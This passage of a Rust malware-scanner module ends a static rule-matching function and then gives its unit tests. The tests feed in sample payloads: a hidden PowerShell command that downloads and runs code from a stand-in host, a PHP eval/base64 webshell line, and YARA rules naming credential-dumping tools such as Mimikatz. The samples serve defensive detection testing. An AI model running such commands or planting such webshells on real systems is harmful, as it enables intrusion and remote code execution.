                        .unwrap_or(false)
                })
            } else {
                rule.hex_patterns.iter().all(|hp| {
                    decode_hex_pattern(hp)
                        .map(|bytes| {
                            contains_subslice(head, &bytes) || contains_subslice(tail, &bytes)
                        })
                        .unwrap_or(false)
                })
            };
            if !hex_ok {
                continue;
            }
        }

        findings.push(StaticFinding {
            rule_id: rule.rule_id.clone(),
            name: rule.id.clone(),
            category: "custom_rule".to_string(),
            severity: rule.severity.to_ascii_lowercase(),
            mitre_id: rule.mitre_id.clone(),
            detail: format!("Matched custom static rule '{}'", rule.name),
            score: severity_to_score(&rule.severity),
        });
    }

    if findings.is_empty() {
        return StaticAnalysis::clean(magic.to_string(), entropy);
    }

    let total_score = findings
        .iter()
        .map(|f| f.score)
        .fold(0u32, |acc, s| acc.saturating_add(s))
        .min(100);

    let verdict = if total_score >= 85 {
        "malicious"
    } else if total_score >= 50 {
        "suspicious"
    } else {
        "advisory"
    };

    let top = findings
        .iter()
        .max_by_key(|f| f.score)
        .expect("findings non-empty");

    let mitre_ids: Vec<String> = findings
        .iter()
        .filter(|f| !f.mitre_id.is_empty())
        .map(|f| f.mitre_id.clone())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect();

    StaticAnalysis {
        verdict: verdict.to_string(),
        score: total_score,
        file_magic: magic.to_string(),
        entropy,
        top_rule_id: Some(top.rule_id.clone()),
        top_rule_level: Some(severity_to_rule_level(&top.severity)),
        top_description: Some(format!("Local static detection: {} ({})", top.name, top.detail)),
        mitre_ids,
        findings,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    fn make_minimal_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut out = Vec::new();
        for (name, data) in entries {
            let nb = name.as_bytes();
            out.extend_from_slice(b"PK\x03\x04");
            out.extend_from_slice(&20u16.to_le_bytes()); // version
            out.extend_from_slice(&0u16.to_le_bytes()); // flags
            out.extend_from_slice(&0u16.to_le_bytes()); // compression (stored)
            out.extend_from_slice(&0u16.to_le_bytes()); // mod time
            out.extend_from_slice(&0u16.to_le_bytes()); // mod date
            out.extend_from_slice(&0u32.to_le_bytes()); // crc32
            out.extend_from_slice(&(data.len() as u32).to_le_bytes()); // comp size
            out.extend_from_slice(&(data.len() as u32).to_le_bytes()); // uncomp size
            out.extend_from_slice(&(nb.len() as u16).to_le_bytes()); // name len
            out.extend_from_slice(&0u16.to_le_bytes()); // extra len
            out.extend_from_slice(nb);
            out.extend_from_slice(data);
        }
        out
    }

    #[test]
    fn detects_eicar_locally_without_vt() {
        let mut payload = Vec::new();
        payload.extend_from_slice(EICAR_PART_A);
        payload.extend_from_slice(EICAR_PART_B);
        let res = inspect_bytes(Path::new("/home/user/Downloads/eicar.com"), &payload, &[], payload.len() as u64, &[]);
        assert_eq!(res.verdict, "malicious");
        assert_eq!(res.score, 100);
        assert_eq!(res.top_rule_id.as_deref(), Some("100020"));
        assert_eq!(res.top_rule_level, Some(12));
    }

    #[test]
    fn detects_pe_masquerading_as_pdf() {
        let mut buf = vec![0u8; 128];
        buf[0..2].copy_from_slice(b"MZ");
        buf[60..64].copy_from_slice(&64u32.to_le_bytes());
        buf[64..68].copy_from_slice(b"PE\0\0");
        let res = inspect_bytes(Path::new("/home/user/Downloads/invoice.pdf"), &buf, &[], buf.len() as u64, &[]);
        assert_eq!(res.file_magic, "pe");
        assert_eq!(res.verdict, "suspicious");
        assert_eq!(res.top_rule_id.as_deref(), Some("100021"));
        assert!(res.mitre_ids.contains(&"T1036.007".to_string()));
    }

    #[test]
    fn detects_ooxml_vba_macro_and_weaponized_zip() {
        let zip_bytes = make_minimal_zip(&[
            ("word/document.xml", b"<doc/>"),
            ("word/vbaProject.bin", b"VBA"),
            ("payload.exe", b"MZ"),
        ]);
        let res = inspect_bytes(Path::new("/home/user/Downloads/report.docm"), &zip_bytes, &[], zip_bytes.len() as u64, &[]);
        assert_eq!(res.file_magic, "zip");
        assert_eq!(res.verdict, "malicious");
        assert!(res.findings.iter().any(|f| f.name == "ooxml_vba_macro"));
        assert!(res.findings.iter().any(|f| f.name == "weaponized_archive_member"));
    }

    #[test]
    fn detects_powershell_and_shell_scripts_without_fp_on_benign() {
        let evil_ps = b"powershell -WindowStyle Hidden -EncodedCommand SQBFAFgA; Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil/x')";
        let res_ps = inspect_bytes(Path::new("/tmp/dropper.ps1"), evil_ps, &[], evil_ps.len() as u64, &[]);
        assert_eq!(res_ps.verdict, "suspicious");
        assert_eq!(res_ps.top_rule_id.as_deref(), Some("100023"));
        assert!(res_ps.mitre_ids.contains(&"T1059.001".to_string()));

        let benign_sh = b"#!/bin/bash\necho 'hello world'\nls -la /home\n";
        let res_ok = inspect_bytes(Path::new("/home/user/hello.sh"), benign_sh, &[], benign_sh.len() as u64, &[]);
        assert!(res_ok.is_clean());
        assert_eq!(res_ok.verdict, "clean");
    }

    #[test]
    fn detects_packed_high_entropy_elf_as_advisory() {
        let mut elf = vec![0u8; 8192];
        elf[0..4].copy_from_slice(b"\x7fELF");
        // Deterministic pseudo-random byte sequence with near-8.0 entropy
        let mut x: u32 = 0x1234_5678;
        for b in &mut elf[4..] {
            x ^= x << 13;
            x ^= x >> 17;
            x ^= x << 5;
            *b = (x & 0xff) as u8;
        }
        let res = inspect_bytes(Path::new("/home/user/Downloads/packed.bin"), &elf, &[], elf.len() as u64, &[]);
        assert_eq!(res.file_magic, "elf");
        assert!(res.entropy >= 7.2);
        assert_eq!(res.verdict, "advisory");
        assert_eq!(res.top_rule_id.as_deref(), Some("100024"));
    }

    #[test]
    fn evaluates_custom_static_rules_file() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("target/soar-test-static-rules");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let rules_path: PathBuf = dir.join("rules.json");
        std::fs::write(
            &rules_path,
            r#"{
              "rules": [
                {
                  "id": "custom_beacon_marker",
                  "name": "Internal Lab Beacon Marker",
                  "rule_id": "100029",
                  "severity": "critical",
                  "mitre_id": "T1055",
                  "extensions": [".bin"],
                  "all_strings": ["ReflectiveLoader", "str8_lab"],
                  "hex_patterns": ["de ad be ef"]
                }
              ]
            }"#,
        )
        .unwrap();

        let rules = load_static_rules(&rules_path).unwrap();
        assert_eq!(rules.len(), 1);
        let sample = b"\xde\xad\xbe\xef something ReflectiveLoader and str8_lab";
        let res = inspect_bytes(Path::new("/home/user/Downloads/test.bin"), sample, &[], sample.len() as u64, &rules);
        assert_eq!(res.verdict, "malicious");
        assert_eq!(res.top_rule_id.as_deref(), Some("100029"));
        assert!(res.mitre_ids.contains(&"T1055".to_string()));

        // Wrong extension must not match
        let res_skip = inspect_bytes(Path::new("/home/user/Downloads/test.txt"), sample, &[], sample.len() as u64, &rules);
        assert!(res_skip.is_clean());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn parses_and_evaluates_yara_rules_from_file_and_directory() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("target/soar-test-yara-rules");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let yar_path: PathBuf = dir.join("community.yar");
        std::fs::write(
            &yar_path,
            r#"
// Community YARA test
rule Webshell_Eval_Test {
    meta:
        description = "PHP eval + base64 webshell"
        severity = "high"
        mitre_id = "T1505.003"
        rule_id = "100027"
        extensions = ".php"
    strings:
        $a = "eval(" nocase
        $b = "base64_decode(" nocase
        $c = "$_POST[" nocase
    condition:
        2 of them
}

rule Beacon_All_Hex {
    meta:
        description = "PE beacon marker"
        severity = "critical"
        mitre_id = "T1055"
        rule_id = "100028"
    strings:
        $mz = { 4D 5A }
        $s1 = "ReflectiveLoader" ascii
    condition:
        all of them
}
"#,
        )
        .unwrap();

        let rules = load_static_rules(&dir).unwrap();
        assert_eq!(rules.len(), 2);

        let php_evil = b"<?php eval(base64_decode($_POST['x'])); ?>";
        let res_php = inspect_bytes(Path::new("/var/www/shell.php"), php_evil, &[], php_evil.len() as u64, &rules);
        assert_eq!(res_php.verdict, "suspicious");
        assert_eq!(res_php.top_rule_id.as_deref(), Some("100027"));
        assert!(res_php.mitre_ids.contains(&"T1505.003".to_string()));

        // Only 1 string match must NOT trigger `2 of them`
        let php_ok = b"<?php echo base64_decode('aGk='); ?>";
        let res_ok = inspect_bytes(Path::new("/var/www/ok.php"), php_ok, &[], php_ok.len() as u64, &rules);
        assert!(res_ok.is_clean());

        // Hex + ASCII `all of them` rule
        let pe_evil = b"MZ\x90\x00ReflectiveLoader";
        let res_pe = inspect_bytes(Path::new("/tmp/x.dll"), pe_evil, &[], pe_evil.len() as u64, &rules);
        assert_eq!(res_pe.verdict, "malicious");
        assert_eq!(res_pe.top_rule_id.as_deref(), Some("100028"));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn yara_wide_string_does_not_double_count_and_hex_is_predecoded() {
        let yar = r#"
rule Wide_Two_Of_Them {
    meta:
        description = "Wide + ASCII single-count check"
        severity = "high"
        rule_id = "100031"
    strings:
        $a = "Mimikatz" ascii wide
        $b = "sekurlsa" ascii
    condition:
        2 of them
}

rule Wide_All_Of_Them {
    meta:
        description = "Wide all-of-them + predecoded hex"
        severity = "critical"
        rule_id = "100032"
    strings:
        $mz = { 4D 5A }
        $w = "CredDump" ascii wide
    condition:
        all of them
}
"#;
        let rules = parse_yara_rules(yar).unwrap();
        assert_eq!(rules.len(), 2);
        // Hex pattern must already be pre-decoded at parse time
        assert_eq!(rules[1].compiled_hex_patterns, vec![Some(vec![0x4D, 0x5A])]);

        // Both ASCII "Mimikatz" AND UTF-16LE "Mimikatz" without "sekurlsa" must count as 1, NOT 2!
        let mut only_a_both_encodings = b"Mimikatz ".to_vec();
        for u in "Mimikatz".encode_utf16() {
            only_a_both_encodings.extend_from_slice(&u.to_le_bytes());
        }
        let res_no_fp = inspect_bytes(
            Path::new("/tmp/sample.bin"),
            &only_a_both_encodings,
            &[],
            only_a_both_encodings.len() as u64,
            &rules[0..1],
        );
        assert!(
            res_no_fp.is_clean(),
            "ascii+wide of one string must not double-count to satisfy `2 of them`"
        );

        // Adding $b satisfies `2 of them`
        let mut both = only_a_both_encodings;
        both.extend_from_slice(b" sekurlsa");
        let res_hit = inspect_bytes(
            Path::new("/tmp/sample.bin"),
            &both,
            &[],
            both.len() as u64,
            &rules[0..1],
        );
        assert_eq!(res_hit.top_rule_id.as_deref(), Some("100031"));

        // `all of them` with MZ + UTF-16LE-only "CredDump" must match without requiring ASCII too
        let mut wide_all = b"MZ\x90\x00".to_vec();
        for u in "CredDump".encode_utf16() {
            wide_all.extend_from_slice(&u.to_le_bytes());
        }
        let res_all = inspect_bytes(
            Path::new("/tmp/dropper.bin"),
            &wide_all,
            &[],
            wide_all.len() as u64,
            &rules[1..2],
        );
        assert_eq!(res_all.top_rule_id.as_deref(), Some("100032"));
    }

    #[cfg(unix)]
    #[test]
    fn collect_rule_files_skips_symlink_cycles_and_caps_depth() {
        use std::os::unix::fs::symlink;

        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("target/soar-test-yara-symlink");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("ok.yar"),
            "rule OkRule {\n strings:\n  $a = \"abc\"\n condition:\n  1 of them\n}\n",
        )
        .unwrap();
        // Self-referential symlink cycle
        symlink(&dir, dir.join("loop_link")).unwrap();

        // Directory deeper than MAX_RULE_DIR_DEPTH
        let mut deep = dir.clone();
        for i in 0..11 {
            deep = deep.join(format!("d{i}"));
        }
        std::fs::create_dir_all(&deep).unwrap();
        std::fs::write(
            deep.join("too_deep.yar"),
            "rule DeepRule {\n strings:\n  $a = \"xyz\"\n condition:\n  1 of them\n}\n",
        )
        .unwrap();

        let rules = load_static_rules(&dir).unwrap();
        assert_eq!(rules.len(), 1);
        assert_eq!(rules[0].id, "OkRule");

        let _ = std::fs::remove_dir_all(&dir);
    }
}
